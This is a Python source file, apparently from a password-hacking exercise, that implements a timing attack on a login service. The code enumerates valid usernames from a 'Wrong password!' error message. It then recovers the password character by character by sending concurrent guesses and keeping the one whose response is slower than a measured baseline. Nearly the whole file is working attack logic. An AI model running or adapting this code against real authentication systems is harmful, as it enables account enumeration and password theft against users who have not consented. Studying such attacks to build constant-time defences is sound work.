import time
import asyncio
from config import CHARSET, BASELINE_REQUESTS, TIMING_MULTIPLIER
from src.hacker.client import AuthClient


class TimingAttack:

    def __init__(self, client):
        self.client: AuthClient = client
        self.threshold = TIMING_MULTIPLIER

    async def measure_baseline(self, login):
        times = []

        for _ in range(BASELINE_REQUESTS):
            start = time.perf_counter()
            await self.client.send({"login": login, "password": "invalid"})
            elapsed = time.perf_counter() - start

            times.append(elapsed)

        avg = sum(times) / len(times)
        self.threshold = avg * TIMING_MULTIPLIER

    async def find_login(self, login_candidates):
        for login in login_candidates:
            response = await self.client.send({"login": login, "password": "password"})
            if response["result"] == "Wrong password!":
                return login

    async def probe_character(self, login, prefix, char):
        attempt = prefix + char
        start = time.perf_counter()
        response = await self.client.send({"login": login, "password": attempt})
        elapsed = time.perf_counter() - start
        return char, elapsed, response

    async def find_password(self, login):
        password = ""
        await self.measure_baseline(login)
        while True:
            tasks = [self.probe_character(login, password, c) for c in CHARSET]
            results = await asyncio.gather(*tasks)

            for char, elapsed, response in results:
                if response["result"] == "Connection success!":
                    return password + char

                if elapsed > self.threshold:
                    password += char
                    break
